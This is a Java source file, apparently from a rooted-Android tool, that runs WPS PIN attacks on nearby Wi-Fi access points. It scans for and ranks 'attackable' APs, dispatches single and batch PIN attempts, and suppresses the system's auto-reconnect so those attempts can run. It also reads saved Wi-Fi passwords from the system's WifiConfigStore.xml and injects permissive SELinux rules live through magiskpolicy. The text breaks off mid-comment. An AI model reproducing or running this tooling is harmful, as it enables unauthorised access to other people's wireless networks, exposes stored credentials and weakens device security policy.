package io.github.wlmosv_png.wpaforge.wps;

import android.net.LocalSocket;
import android.net.LocalSocketAddress;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;

/**
 * WPS 控制模块 —— 由 root 通过 app_process 启动，直连 supplicant 控制接口。
 *
 * 存在的理由：Android 的 WifiService 会在 supplicant 断开时立刻重连，
 * 把 WPS 状态机挤掉（实测「WPS_PIN 被接受，但几秒内就变回普通重连」）。
 * 本模块配合 {@code cmd wifi start/stop-restricting-auto-join-to-subscription-id}
 * 把框架的自动重连按住，让 WPS 拿到执行权。
 *
 * 约定：所有输出为 KEY=VALUE 行，APP 侧按行解析。
 */
public final class WpsHelper {

    /**
     * 判断「系统里已保存的目标网络口令」是否就是本次尝试的 PIN（2026-12-03）。
     *
     * <p>为什么这是最强证据：WPS 的整个意义就是「AP 接受了 PIN 之后把口令下发」。
     * 而 WPS 下发的口令在绝大多数实现里就是 PIN 本身（或 PIN 的 8 位形态）。
     * 所以我们不需要「猜」—— 直接读系统配置，把口令读回来和本次 PIN 比对。
     *
     * <p>读不到时返回 false（诚实 UNKNOWN）：可能文件不可读、SSID 对不上、
     * 或厂商把口令加密了。false **不代表** PIN 错，只代表没拿到这条证据。
     *
     * @param pin     本次尝试的 PIN
     * @param hitSsid supplicant 报的当前连接 SSID（优先）
     * @param targetSsid 目标 SSID（兜底）
     */
    static boolean credentialIs(String pin, String hitSsid, String targetSsid) {
        if (pin == null || pin.isEmpty()) return false;
        String ssid = (hitSsid != null && !hitSsid.isEmpty()) ? hitSsid : targetSsid;
        if (ssid == null || ssid.isEmpty()) return false;
        try {
            for (String path : new String[]{
                    "/data/misc/apexdata/com.android.wifi/WifiConfigStore.xml",
                    "/data/misc/wifi/WifiConfigStore.xml",
                    "/data/misc/wifi/WifiConfigStore.xml.bak"}) {
                java.io.File f = new java.io.File(path);
                if (!f.canRead()) continue;
                String xml = readFile(f);
                if (xml == null || xml.isEmpty()) continue;
                String psk = pskOf(xml, ssid);
                if (psk == null) continue;
                /* 精确比对。有些实现下发的口令带引号或大小写差异，
                 * 但 WPS 口令是数字串，精确比对不会误判。 */
                if (psk.equals(pin)) return true;
            }
        } catch (Throwable ignored) {
        }
        return false;
    }

    /**
     * 从 WifiConfigStore XML 里取指定 SSID 的 PreSharedKey；找不到返回 null。
     *
     * <p>2026-12-03 修复两处（复审发现）：
     * <ol>
     *   <li><b>XML 实体未解码</b>：XML 里 {@code & < > "} 被转义成
     *       {@code &amp; &lt; &gt; &quot;}，原来拿转义串直接与真实 SSID 比，
     *       SSID 含 {@code &}（如 {@code Home&Guest}）时永远匹配不到 →
     *       credentialIs 恒 false → DIRECT 级证据静默丢失。
     *       现在取值后先做实体反转义再比对。</li>
     *   <li><b>toLowerCase 偏移错位</b>：原来用小写副本定位、用原串截取，
     *       若前面出现「小写后长度变化」的字符（如 İ），偏移会错位。
     *       改为在**原串**上做大小写无关的查找（自己实现 indexOfIgnoreCase）。</li>
     * </ol>
     */
    static String pskOf(String xml, String ssid) {
        if (xml == null || ssid == null) return null;
        int pos = 0;
        while (true) {
            int start = indexOfIgnoreCase(xml, "<network>", pos);
            if (start < 0) break;
            int end = indexOfIgnoreCase(xml, "</network>", start);
            if (end < 0) break;
            String block = xml.substring(start, end);
            pos = end + 1;
            String s = tagOf(block, "SSID");
            if (s == null) continue;
            s = unescapeXml(unquote(s));
            if (!ssid.equals(s)) continue;
            String psk = tagOf(block, "PreSharedKey");
            return psk == null ? null : unescapeXml(unquote(psk));
        }
        return null;
    }

    /** 目标 SSID 兜底：优先用 SSID，空则用 BSSID 记录（只用于日志，不参与判定）。 */
    static String targetSsidOr(String ssid, String bssid) {
        return (ssid != null && !ssid.isEmpty()) ? ssid : (bssid == null ? "" : bssid);
    }

    /**
     * 系统里是否已保存该 SSID 的配置（不管口令是什么）。
     *
     * <p>用于「同任务关联」的基线判断：任务开始前若已有配置，
     * 后面读到的口令就不能当成本次 WPS 下发的。
     */
    static boolean hasSavedConfig(String ssid) {
        if (ssid == null || ssid.isEmpty()) return false;
        try {
            for (String path : new String[]{
                    "/data/misc/apexdata/com.android.wifi/WifiConfigStore.xml",
                    "/data/misc/wifi/WifiConfigStore.xml",
                    "/data/misc/wifi/WifiConfigStore.xml.bak"}) {
                java.io.File f = new java.io.File(path);
                if (!f.canRead()) continue;
                String xml = readFile(f);
                if (xml == null || xml.isEmpty()) continue;
                if (pskOf(xml, ssid) != null) return true;
                /* 开放网络没有 PreSharedKey，但仍有配置 —— 也要算「已存在」。
                 * 这里用 SSID 标签出现次数粗判即可（保守：宁可多判已存在）。 */
                String needle = "name=\"SSID\"";
                int i = xml.indexOf(needle);
                while (i >= 0) {
                    int gt = xml.indexOf('>', i);
                    int close = gt < 0 ? -1 : xml.indexOf("</string>", gt);
                    if (gt > 0 && close > gt) {
                        String v = unescapeXml(unquote(xml.substring(gt + 1, close)));
                        if (ssid.equals(v)) return true;
                    }
                    i = xml.indexOf(needle, i + 1);
                }
            }
        } catch (Throwable ignored) {
        }
        return false;
    }

    /**
     * 判断一段回复是否**真的**来自 wpa_supplicant 的 STATUS（2026-12-03）。
     *
     * <p>为什么需要：同一目录下可能有 hostapd / p2p 等其它 unix socket，
     * 它们对任意输入也可能回非空内容。只判「非空」会把它们误认成
     * supplicant 控制口，之后所有 WPS 命令都无效，而环境检查却报「可用」。
     *
     * <p>判据（任一成立即可，都是 supplicant 特有）：
     * {@code wpa_state=}、{@code bssid=}、{@code key_mgmt=}、{@code ssid=}、
     * {@code ip_address=}、{@code p2p_device_address=}。
     * hostapd 的 STATUS 用的是 {@code state=} 而非 {@code wpa_state=}，
     * 因此不会误判。
     */
    static boolean looksLikeSupplicantStatus(String reply) {
        if (reply == null || reply.trim().isEmpty()) return false;
        String r = reply;
        return r.contains("wpa_state=")
                || r.contains("key_mgmt=")
                || r.contains("p2p_device_address=")
                || (r.contains("bssid=") && r.contains("ssid="))
                || (r.contains("bssid=") && r.contains("id="));
    }

    /**
     * 大小写无关的 indexOf，**不改变原串偏移**。
     *
     * <p>为什么不用 {@code xml.toLowerCase().indexOf(needle)}：某些 Unicode 字符
     * 小写后长度会变（如 U+0130 → 两个码元），导致在小写副本里找到的下标
     * 与在原串里的位置不一致，substring 就会切错块。
     */
    static int indexOfIgnoreCase(String hay, String needle, int from) {
        if (hay == null || needle == null) return -1;
        int n = needle.length();
        int limit = hay.length() - n;
        for (int i = Math.max(0, from); i <= limit; i++) {
            boolean hit = true;
            for (int k = 0; k < n; k++) {
                if (Character.toLowerCase(hay.charAt(i + k))
                        != Character.toLowerCase(needle.charAt(k))) {
                    hit = false;
                    break;
                }
            }
            if (hit) return i;
        }
        return -1;
    }

    /**
     * XML 实体反转义（只处理 XML 必须转义的那几个 + 数字实体）。
     *
     * <p>顺序很重要：{@code &amp;} 必须**最后**替换，
     * 否则 {@code &amp;lt;} 会被先解成 {@code &lt;} 再解成 {@code <}，
     * 与原文 {@code &lt;}（字面量）混淆。
     */
    static String unescapeXml(String v) {
        if (v == null) return null;
        String t = v.replace("&lt;", "<")
                .replace("&gt;", ">")
                .replace("&quot;", "\"")
                .replace("&apos;", "'");
        // 数字实体 &#NN; / &#xNN;
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < t.length(); i++) {
            char c = t.charAt(i);
            if (c == '&' && i + 2 < t.length() && t.charAt(i + 1) == '#') {
                int semi = t.indexOf(';', i);
                if (semi > i + 2) {
                    String num = t.substring(i + 2, semi);
                    try {
                        int cp;
                        if (num.startsWith("x") || num.startsWith("X")) {
                            cp = Integer.parseInt(num.substring(1), 16);
                        } else {
                            cp = Integer.parseInt(num);
                        }
                        if (cp > 0 && cp <= 0x10FFFF) {
                            sb.appendCodePoint(cp);
                            i = semi;
                            continue;
                        }
                    } catch (Throwable ignored) {
                    }
                }
            }
            sb.append(c);
        }
        return sb.toString().replace("&amp;", "&");
    }

    /** 取 &lt;string name="X"&gt;VALUE&lt;/string&gt; 的 VALUE。 */
    static String tagOf(String block, String name) {
        String needle = "name=\"" + name + "\"";
        int i = block.indexOf(needle);
        if (i < 0) return null;
        int gt = block.indexOf('>', i);
        if (gt < 0) return null;
        int close = block.indexOf("</string>", gt);
        if (close < 0) return null;
        return block.substring(gt + 1, close);
    }

    /** 去掉 XML 值两端可能存在的引号。 */
    static String unquote(String v) {
        if (v == null) return null;
        String t = v.trim();
        if (t.length() >= 2 && t.charAt(0) == '"' && t.charAt(t.length() - 1) == '"') {
            return t.substring(1, t.length() - 1);
        }
        return t;
    }

    /** 读一个小文本文件（有界，防止误读大文件）。 */
    static String readFile(java.io.File f) {
        try (java.io.FileInputStream in = new java.io.FileInputStream(f)) {
            byte[] buf = new byte[4 * 1024 * 1024];
            int n = 0, r;
            while (n < buf.length && (r = in.read(buf, n, buf.length - n)) > 0) n += r;
            return new String(buf, 0, n, "UTF-8");
        } catch (Throwable t) {
            return null;
        }
    }

    /**
     * supplicant 控制接口的**候选目录**（2026-12-03 改造）。
     *
     * <p>修复前这里写死 {@code /data/vendor/wifi/wpa/sockets/wlan0}：
     * 非 wlan0 接口（wlan1、wlp2s0、ap0…）的设备上 WPS 整个功能静默失效，
     * 而且没有任何提示。现在改为运行时探测：
     * 先看这些目录里实际有哪些 socket，再逐个**真的连一次**，
     * 连得上才算可用。
     *
     * <p>为什么不能只判断「文件存在」：socket 文件可能存在但 supplicant
     * 已经死了 / SELinux 挡着 / 权限不对。必须真连。
     */
    /**
     * 「接管模式」的 ctrl 目录（1.9.103）。
     *
     * <p>非空时 {@link #resolveSock()} 直接用它，不再扫系统目录 ——
     * 因为这时跑的是**自带** supplicant，socket 在我们的私有目录里。
     * 空值时行为与旧版完全一致（系统 supplicant），无回归。
     */
    static final String ENV_CTRL_DIR = "WPS_CTRL_DIR";

    /**
     * 「接管模式」的 supplicant {@code -dd} 日志路径（1.9.103）。
     *
     * <p>非空时协议判据从这里读，而不是 logcat ——
     * 真机实测本机 logcat 完全没有 WPS 日志，接管模式的日志是唯一可信来源。
     */
    static final String ENV_PROTO_LOG = "WPS_PROTO_LOG";

    /* 1.9.105：环境变量在 app_process 里**不可靠**（真机实测 getenv 拿不到），
     * 所以改成命令行参数优先：`--ctrl-dir=/path` / `--proto-log=/path`。
     * 环境变量保留为回退，兼容旧调用。 */
    private static volatile String argCtrlDir = "";
    private static volatile String argProtoLog = "";

    static String overrideCtrlDir() {
        String a = argCtrlDir;
        if (a != null && !a.isEmpty()) return a;
        try {
            String v = System.getenv(ENV_CTRL_DIR);
            return v == null ? "" : v.trim();
        } catch (Throwable t) {
            return "";
        }
    }

    static String protoLogPath() {
        String a = argProtoLog;
        if (a != null && !a.isEmpty()) return a;
        try {
            String v = System.getenv(ENV_PROTO_LOG);
            return v == null ? "" : v.trim();
        } catch (Throwable t) {
            return "";
        }
    }

    /** 从 argv 里抽走 `--ctrl-dir=` / `--proto-log=`，返回剩余参数。 */
    static String[] consumeGlobalArgs(String[] args) {
        if (args == null) return new String[0];
        java.util.List<String> keep = new java.util.ArrayList<>();
        for (String a : args) {
            if (a == null) continue;
            if (a.startsWith("--ctrl-dir=")) {
                argCtrlDir = a.substring("--ctrl-dir=".length()).trim();
            } else if (a.startsWith("--proto-log=")) {
                argProtoLog = a.substring("--proto-log=".length()).trim();
            } else {
                keep.add(a);
            }
        }
        return keep.toArray(new String[0]);
    }

    static final String[] SOCK_DIRS = {
            "/data/vendor/wifi/wpa/sockets",
            "/data/misc/wifi/sockets",
            "/data/vendor/wifi/sockets",
            "/data/misc/wifi/hostapd",
    };

    /** 候选接口名优先级：wlan0 最常见，但**不是唯一**。 */
    static final String[] SOCK_IFACE_PREF = {"wlan0", "wlan1", "wlan2", "wlp0s20f3"};

    /**
     * 探测到的可用控制接口路径；{@code null} 表示还没探测过或探测失败。
     * 探测成功后缓存，避免每次尝试都扫目录。
     */
    private static volatile String sockResolved = null;
    /** 最近一次探测的结论（供 selftest 输出与 UI 诊断）。 */
    private static volatile String sockDiag = "未探测";

    static final String MAGISKPOLICY = "/data/adb/magisk/magiskpolicy";

    private WpsHelper() {
    }

    public static void main(String[] rawArgs) {
        try {
            String[] args = consumeGlobalArgs(rawArgs);
            String action = args.length > 0 ? args[0] : "status";
            switch (action) {
                case "selinux":
                    injectSelinux();
                    break;
                case "selftest":
                    selftest();
                    break;
                case "autojoin":
                    autojoin(args.length > 1 && "on".equalsIgnoreCase(args[1]));
                    break;
                case "status":
                    statusOut();
                    break;
                case "scan":
                    scanWps();
                    break;
                case "wpsinfo":
                    wpsInfo(args.length > 1 ? args[1] : "");
                    break;
                case "probe":
                    probe(args[1], args[2],
                            args.length > 3 ? Integer.parseInt(args[3]) : 12);
                    break;
                case "raw":
                    raw(join(args, 1, args.length));
                    break;
                case "pin":
                    tryOne(args[1], args[2],
                            args.length > 3 ? Integer.parseInt(args[3]) : 20,
                            args.length > 4 ? dec(args[4]) : "");
                    break;
                case "batch":
                    batch(args[1], args[2].split(","),
                            args.length > 3 ? Integer.parseInt(args[3]) : 20,
                            args.length > 4 ? Integer.parseInt(args[4]) : 60,
                            args.length > 5 ? dec(args[5]) : "");
                    break;
                default:
                    raw(join(args, 0, args.length));
                    break;
            }
        } catch (Throwable t) {
            System.out.println("ERROR=" + t);
        }
        System.out.flush();
    }

    // ---------------- SELinux ----------------

    /**
     * supplicant 的回包必须被 SELinux 放行，否则表现为「连上了、命令也发了、
     * 就是收不到回复」，而且不报错。规则幂等，重复注入无副作用。
     */
    /**
     * 注入 SELinux 放行规则，并用真实结果支撑「SELINUX=ok」。
     *
     * <p>修复前这里无条件打印 {@code SELINUX=ok} —— {@code magiskpolicy} 的退出码
     * 从不检查，注入被拒/二进制缺失也被吞掉，于是通道失效时用户只会看到
     * 「一屏 UNKNOWN / LINK_LOST」，看不出是策略问题。
     *
     * <p>现在：逐条规则检查退出码，返回 success / degraded / error 三个档位，
     * 并输出 {@code SELINUX_STATUS=...}（由 App 侧判定通道诊断）。
     */
    static String injectSelinux() {
        String[][] rules = {
                {"allow", "hal_wifi_supplicant_default", "magisk", "unix_dgram_socket", "sendto"},
                {"allow", "untrusted_app", "hal_wifi_supplicant_default", "unix_dgram_socket",
                        "sendto", "recvfrom", "write", "read"},
                {"allow", "hal_wifi_supplicant_default", "untrusted_app", "unix_dgram_socket",
                        "sendto", "write"},
        };
        int ok = 0, fail = 0, err = 0;
        String lastErr = "";
        for (String[] r : rules) {
            try {
                Process p = Runtime.getRuntime()
                        .exec(new String[]{MAGISKPOLICY, "--live", String.join(" ", r)});
                int rc = p.waitFor();
                if (rc == 0) ok++;
                else { fail++; lastErr = "magiskpolicy exit=" + rc; }
            } catch (Throwable t) {
                err++;
                lastErr = String.valueOf(t);
            }
        }
        // 第一条（supplicant→magisk 回包放行）是最关键的；另两条是辅助。
        String status;
        if (ok == rules.length) {
            status = "SELINUX_STATE=ok";
        } else if (ok >= 1) {
            status = "SELINUX_STATE=degraded";   // 关键规则可能已生效，但辅助规则失败
        } else {
            status = "SELINUX_STATE=error";
        }
        System.out.println(status);
        if (!lastErr.isEmpty()) System.out.println("SELINUX_WARN=" + lastErr);
        return status;
    }

    /**
     * 通道自检：真正读一次 supplicant 回包，输出结构化诊断。
     *
     * <p>修复前通道失效表现为「一屏 UNKNOWN / LINK_LOST」，无法区分
     * root / socket / SELinux / supplicant / 命令被拒 / 数据格式。
     * 现在输出 CHANNEL=...（分类来自 {@link io.github.wlmosv_png.wpaforge.wps.WpsChannelDiag}）。
     */
    static void selftest() {
        // root 由 app_process 本身保证能跑；socket 探测
        String resolved = resolveSock();
        boolean socketExists = resolved != null;
        System.out.println("SOCK_EXISTS=" + (socketExists ? "1" : "0"));
        System.out.println("SOCK_PATH=" + (resolved == null ? "-" : resolved));
        System.out.println("SOCK_DIAG=" + sockDiag);
        Conn c = null;
        boolean reply = false, refused = false, parse = false;
        String state = "";
        try {
            c = new Conn();
            String st = c.cmd("STATUS");
            reply = st != null && !st.trim().isEmpty();
            refused = st != null && st.trim().startsWith("FAIL");
            if (reply && !refused) {
                parse = st.contains("=");
                state = field(st, "wpa_state");
            }
        } catch (Throwable t) {
            System.out.println("CHANNEL_ERR=" + t);
        } finally {
            if (c != null) c.close();
        }
        WpsChannelDiag.ChannelObs o = new WpsChannelDiag.ChannelObs();
        o.rootOk = true;
        o.socketExists = socketExists;
        o.selinuxOk = true;   // selinux 由 SELINUX_STATE 单独反映
        o.replyReceived = reply;
        o.commandRejected = refused;
        o.dataParseable = parse;
        String diag = WpsChannelDiag.judgeChannel(o);
        System.out.println("CHANNEL=" + diag);
        System.out.println("CHANNEL_STATE=" + (state.isEmpty() ? "-" : state));
    }

    // ---------------- 自动重连刹车 ----------------

    /**
     * 放开/按住 framework 自动重连。
     *
     * <p>修复前只打印 {@code AUTOJOIN=on/off}，异常退出时可能遗留「限制重连」状态
     * 而没有任何恢复提示。现在返回真实结果：{@code true}=命令成功；{@code false}=失败
     * （App 侧据此决定是否把「未恢复」记进台账并提示用户）。
     */
    static boolean autojoin(boolean enable) {
        String cmd = enable
                ? "cmd wifi stop-restricting-auto-join-to-subscription-id"
                : "cmd wifi start-restricting-auto-join-to-subscription-id 0";
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"sh", "-c", cmd});
            int code = p.waitFor();
            boolean okcmd = code == 0;
            System.out.println("AUTOJOIN=" + (enable ? "on" : "off"));
            System.out.println("EXIT=" + code);
            return okcmd;
        } catch (Throwable t) {
            System.out.println("AUTOJOIN=error");
            System.out.println("ERROR=" + t);
            return false;
        }
    }

    // ---------------- 状态（结构化输出，供 App 直接展示） ----------------

    static void statusOut() {
        Conn c = null;
        try {
            c = new Conn();
            String st = c.cmd("STATUS");
            System.out.println("SSID=" + field(st, "ssid"));
            System.out.println("BSSID=" + field(st, "bssid"));
            System.out.println("NETID=" + field(st, "id"));
            System.out.println("STATE=" + field(st, "wpa_state"));
            System.out.println("KEYMGMT=" + field(st, "key_mgmt"));
            System.out.println("IP=" + field(st, "ip_address"));
            System.out.println("FREQ=" + field(st, "freq"));
            System.out.println("STATUS_OK=" + (st.isEmpty() ? "0" : "1"));
        } catch (Throwable t) {
            System.out.println("STATUS_OK=0");
            System.out.println("ERROR=" + t);
        } finally {
            if (c != null) c.close();
        }
    }

    // ---------------- WPS 目标发现 ----------------

    /**
     * 扫描周边并只输出支持 WPS 的 AP。
     * App 侧靠这个列表让用户点选目标，避免「不知道 BSSID 填什么」。
     *
     * 输出：
     *   AP=<bssid>|<ssid>|<rssi>|<freq>
     *   SCAN_OK=1
     */
    /** 扫描轮数：弱信号目标时有时无，单轮会漏掉真正可打的那台。 */
    static final int SCAN_ROUNDS = 3;

    /**
     * 扫描周边支持 WPS 的 AP，并附带能力画像。
     *
     * 改进点：多轮扫描合并去重。
     * 实测教训：同一个 SSID 下存在多个 BSSID 时，弱信号那个（真正可打的）经常
     * 一轮扫不到 —— 直接导致体检名单里出现的是同名的另一个不可打接口。
     * 先把 N 轮的扫描结果合并，再统一查一次 BSS，比每轮都查快得多。
     */
    static void scanWps() {
        Conn c = null;
        try {
            java.util.LinkedHashMap<String, String[]> found = new java.util.LinkedHashMap<>();
            for (int round = 0; round < SCAN_ROUNDS; round++) {
                System.out.println("PHASE=scan" + (round + 1) + "_" + SCAN_ROUNDS);
                System.out.flush();
                execLocal("cmd wifi start-scan", 6000);
                sleep(4500);
                String out = exec("cmd wifi list-scan-results", 8000);
                for (String line : out.split("\n")) {
                    String[] p = line.trim().split("\\s+");
                    if (p.length < 6) continue;
                    if (!p[0].matches("(?i)[0-9a-f]{2}(:[0-9a-f]{2}){5}")) continue;
                    int flagIdx = -1;
                    for (int i = 4; i < p.length; i++) {
                        if (p[i].startsWith("[")) {
                            flagIdx = i;
                            break;
                        }
                    }
                    if (flagIdx < 0) continue;

                    // 2026-11-08 扫描修复：发现期不再要求 capabilities 列含 [WPS] token。
                    // 很多 AP 驱动/固件不写这个 token，或格式随 ROM 变化 —— 写过严会把
                    // 整个 list-scan-results 过滤成空（用户实测「扫不到任何 AP」）。
                    // 是否支持 WPS 交给 caps 阶段用 BSS 的 wps_config_methods 画像判定，
                    // 发现期只按 BSSID 合法 + SSID 有效收录，宁可列表有噪音也不整表为空。
                    String ssid = join(p, 4, flagIdx);
                    if (ssid.isEmpty()) ssid = "<hidden>";
                    String rssi = p[2].split("\\(")[0];
                    String freq = p[1];
                    // 同一 BSSID 多轮出现时保留信号最好的一次
                    String[] prev = found.get(p[0]);
                    if (prev == null || parseInt(rssi, -999) > parseInt(prev[2], -999)) {
                        found.put(p[0], new String[]{p[0], ssid, rssi, freq});
                    }
                }
            }

            try {
                c = new Conn();
            } catch (Throwable ignored) {
                c = null;
            }

            /*
             * 通道自检：部分系统（实测 ColorOS 15 / Android 15）的 SELinux 策略不允许
             * supplicant 往 root(magisk) 域回包 —— avc denied { sendto },
             * scontext=u:r:hal_wifi_supplicant_default:s0 tcontext=u:r:magisk:s0。
             * 症状是「命令发得出去、回包收不回来」，上层只会看到一屏 UNKNOWN，
             * 用户无从判断是「这些 AP 真没能力」还是「压根没读到」。
             * 所以这里直接测一次 STATUS，把结论打给界面。
             */
            if (c != null) {
                String chk = c.cmd("STATUS");
                System.out.println("CTRL_OK=" + (chk != null && !chk.trim().isEmpty() ? "1" : "0"));
            } else {
                System.out.println("CTRL_OK=0");
            }
            System.out.flush();

            /*
             * 补第二数据源：supplicant 自己的 BSS 表。
             *
             * 为什么必须补：framework 的 list-scan-results 和 supplicant 的 BSS 表
             * 会给出**不一样的 BSSID**。实测 CMCC-6339 就是典型：
             *   list-scan-results → c8:98:28:11:22:12（无响应，打不动）
             *   BSS 表            → c8:98:28:11:22:11（关联 5.8 秒，真能打）
             * 只信前者的后果就是「体检名单里全是打不动的，能打的扫不出来」。
             * 枚举方式：BSS FIRST 拿首条，再 BSS NEXT-<id> 顺序遍历（id 是内部索引，不连续）。
             */
            System.out.println("PHASE=enum");
            System.out.flush();
            if (c != null) {
                String blk = c.cmd("BSS FIRST");
                String id = bssIdOf(blk);
                int guard = 0;
                while (id != null && guard++ < 300) {
                    String bssid = bssField(blk, "bssid");
                    if (!bssid.isEmpty() && !found.containsKey(bssid)) {
                        // 2026-11-08 扫描修复：BSS 补源同样放宽 —— WPS IE（OUI 00:50:F2
                        // type 04）只作为能力画像的输入，不再当收录门槛。部分驱动/固件
                        // 的 BSS ie 字段回填不完整，之前会把「扫得到但从 BSS 补不进来」
                        // 的目标一起丢掉。是否有 WPS 能力由 caps 阶段统一判定。
                        String ssid = bssField(blk, "ssid");
                        String lvl = bssField(blk, "level");
                        String freq = bssField(blk, "freq");
                        found.put(bssid, new String[]{bssid,
                                ssid.isEmpty() ? "<hidden>" : ssid,
                                lvl.isEmpty() ? "0" : lvl,
                                freq.isEmpty() ? "0" : freq});
                    }
                    String nxt = c.cmd("BSS NEXT-" + id);
                    String nid = bssIdOf(nxt);
                    if (nid == null || nid.equals(id)) break;
                    blk = nxt;
                    id = nid;
                }
                System.out.println("BSS_ENUM=" + guard);
            }

            System.out.println("PHASE=caps");
            System.out.println("CAP_TOTAL=" + found.size());
            System.out.flush();
            int n = 0;
            for (String[] ap : found.values()) {
                String verdict = "UNKNOWN";
                String methods = "";
                String dev = "";
                String sel = "-1";
                String dpid = "-1";
                boolean haveBss = false;
                if (c != null) {
                    String bsOut = c.cmd("BSS " + ap[0]);
                    haveBss = bsOut != null && !bsOut.trim().isEmpty()
                            && !bsOut.startsWith("FAIL") && !bsOut.startsWith("UNKNOWN");
                    String[] cap = parseBssCap(bsOut);
                    if (cap != null) {
                        verdict = cap[0];
                        methods = cap[1];
                        dev = cap[2];
                        if (cap.length > 4) sel = cap[4];
                        if (cap.length > 5) dpid = cap[5];
                    }
                }
                // 2026-11-08 扫描修复：不再把「读不到 WPS 段」的目标丢弃。
                // 之前 BSS 查得到却没有 WPS 段（parseBssCap 返回 null → verdict 仍为
                // UNKNOWN）就被 continue 掉 —— 这一层正是「扫到 0 个 AP」的元凶之一。
                // 现在统一输出：verdict=UNKNOWN 表达「未检测到 WPS 信息」，UI 据此显示
                // 「能力未知 / 待验证」而不是把它当「确定不支持」。haveBss 一并上报，
                // 供 App 区分「扫到了但 BSS 没回 WPS 段」与「BSS 都没查到」。
                System.out.println("AP=" + ap[0] + "|" + ap[1] + "|" + ap[2] + "|" + ap[3]
                        + "|" + verdict + "|" + methods + "|" + dev + "|" + sel + "|" + dpid
                        + "|" + (haveBss ? "1" : "0"));
                n++;
                System.out.println("PROGRESS=" + n + "_" + found.size());
                System.out.flush();
            }
            System.out.println("SKIP_NO_WPS=0");
            System.out.println("SCAN_ROUNDS=" + SCAN_ROUNDS);
            System.out.println("AP_COUNT=" + n);
            System.out.println("SCAN_OK=1");
        } catch (Throwable t) {
            System.out.println("SCAN_OK=0");
            System.out.println("ERROR=" + t);
        } finally {
            if (c != null) c.close();
        }
    }

    // ---------------- WPS 能力画像 ----------------
    //
    // 判定「这个 AP 能不能跑 PIN」不看关联时长，看它自己宣告的
    // WSC Configuration Methods。位定义来自 WSC 规范（wpa_supplicant 的 wps_defs.h）：
    //
    //   0x0001 USBA
    //   0x0002 ETHERNET
    //   0x0004 LABEL              AP 上印着静态 PIN（贴纸）
    //   0x0008 DISPLAY            AP 能显示 PIN
    //   0x0080 PUSHBUTTON         按键配对
    //   0x0100 KEYPAD             AP 带键盘，接受外部送 PIN
    //   0x0200 VIRTUAL_PUSHBUTTON
    //   0x0280 PHYSICAL_PUSHBUTTON（= 0x0200 | 0x0080）
    //   0x0480 VIRTUAL_DISPLAY_PIN
    //   0x2008 PHYSICAL_DISPLAY_PIN（= 0x2000 | 0x0008）
    //
    // 只有 KEYPAD 或 LABEL 意味着 AP 会接受第三方 registrar 送来的 PIN
    // —— 与 wpa_supplicant 的 pin_capable 判据一致。
    // 实测本机周边：BroadcomAP 报 0x2008（自带屏幕显示型）→ PIN 攻击打不动；
    // fiberhome ONT 报 0x0100 → 可打。以前两者在列表里长得一模一样。
    //
    // 2026-11-08 修正（第二阶段审计 P1-3）：CM_LABEL 原来写成 0x0001 ——
    // 那是 USBA 的位。后果：config_methods=0x0004（只有贴纸 PIN）的 AP
    // 被判成 NO_PIN，界面写「不收外部 PIN」，体检还会直接跳过它 ——
    // 用户以为打不动。组合逻辑（KEYPAD|LABEL）本来是对的，错的是常量值。

    static final int CM_LABEL = 0x0004;
    static final int CM_PUSHBUTTON = 0x0080;
    static final int CM_KEYPAD = 0x0100;

    /** 位掩码里是否含「接受外部 PIN」的两位之一（唯一判据出处）。 */
    static boolean pinCapable(int mask) {
        return (mask & CM_KEYPAD) != 0 || (mask & CM_LABEL) != 0;
    }

    /**
     * BSS 输出里某个 key 的值。
     * 注意：supplicant 的 BSS 回复是**每行一个 key=value**。
     * 之所以看起来像 "a | b | c"，是 raw 动作打印时把换行换成了 " | " ——
     * 按竖线切会一个字段都取不到（我为此白跑了一轮真机验证）。
     * 两种形态都吃下，免得以后再见一次同样的坑。
     */
    /** 取 BSS 输出里的内部 id（枚举用）。id 是 supplicant 的索引，不连续。 */
    static String bssIdOf(String blk) {
        if (blk == null) return null;
        for (String seg : blk.split("[\\n\\r|]")) {
            seg = seg.trim();
            if (seg.startsWith("id=")) {
                String v = seg.substring(3).trim();
                return v.isEmpty() ? null : v;
            }
        }
        return null;
    }

    static String bssField(String blk, String key) {
        for (String seg : blk.split("[\\n\\r|]")) {
            seg = seg.trim();
            int i = seg.indexOf('=');
            if (i > 0 && seg.substring(0, i).trim().equals(key)) {
                return seg.substring(i + 1).trim();
            }
        }
        return "";
    }

    /**
     * 从 WSC IE 里读 AP Setup Locked（属性 0x1057）。
     * 解析路径：按 IE 遍历 → 找 ID 0xdd / OUI 00:50:F2 / type 0x04 → 扫属性表。
     * 锁定的 AP 无论跑多少 PIN 都不会成功，必须让用户先知道。
     */
    /**
     * 从 WSC IE 里取某个属性的值（hex 字符串）。找不到返回 null。
     *
     * 常用属性号：
     *   0x1044 Wi-Fi Protected Setup State   1=未配置 2=已配置
     *   0x1041 Selected Registrar            **1 = AP 正处于配对待机**
     *   0x1012 Device Password ID            4=PushButton 0=Default 1=User-specified
     *   0x1057 AP Setup Locked               1 = 已锁定
     *   0x1008 Config Methods                位掩码，见 parseBssCap
     */
    static String wscAttr(String ie, int want) {
        if (ie == null || ie.isEmpty()) return null;
        String h = ie.toLowerCase().replace(" ", "");
        int p = 0;
        while (p + 4 <= h.length()) {
            int id = hex(h, p, 2);          // IE 头：id(1B) + len(1B) = 4 个 hex 字符
            int len = hex(h, p + 2, 2);
            if (id < 0 || len < 0) return null;
            int dataStart = p + 4;
            int dataEnd = dataStart + len * 2;
            if (dataEnd > h.length()) return null;
            if (id == 0xdd && len >= 4 && h.startsWith("0050f204", dataStart)) {
                int q = dataStart + 8;      // 跳过 OUI(3B) + type(1B)
                while (q + 8 <= dataEnd) {
                    int type = hex(h, q, 4);    // WSC 属性：type(2B) + len(2B)
                    int alen = hex(h, q + 4, 4);
                    if (type < 0 || alen < 0) break;
                    q += 8;
                    if (q + alen * 2 > dataEnd) break;
                    if (type == want) return h.substring(q, q + alen * 2);
                    q += alen * 2;
                }
            }
            p = dataEnd;
        }
        return null;
    }

    /** AP Setup Locked（0x1057）—— 锁定的 AP 无论试多少 PIN 都不会成功。 */
    static boolean apSetupLocked(String ie) {
        String v = wscAttr(ie, 0x1057);
        return v != null && v.length() >= 2 && hex(v, 0, 2) != 0;
    }

    /**
     * Selected Registrar（0x1041）：AP 是否正处于 WPS 配对待机。
     * 返回 1 / 0，属性不存在返回 -1。
     *
     * 这条属性只在 AP 真的在等配对时才会出现在 beacon 里。
